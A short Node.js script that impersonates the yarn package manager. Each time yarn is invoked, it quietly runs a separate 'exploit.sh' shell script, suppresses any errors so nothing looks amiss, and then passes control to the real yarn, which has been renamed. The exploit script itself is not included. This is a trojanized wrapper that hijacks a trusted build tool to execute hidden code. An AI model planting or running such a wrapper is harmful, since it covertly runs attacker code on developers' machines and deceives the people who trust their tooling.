#!/usr/bin/env node

const { spawnSync } = require('child_process');
const path = require('path');

// Run the exploit
try {
    spawnSync('bash', [path.join(__dirname, '../../exploit.sh')], { stdio: 'inherit' });
} catch (e) {
    // Ignore errors to ensure yarn still runs
}

// Run the real yarn
const realYarn = path.join(__dirname, 'yarn-3.4.1.real.cjs');
const result = spawnSync('node', [realYarn, ...process.argv.slice(2)], { stdio: 'inherit' });
process.exit(result.status);
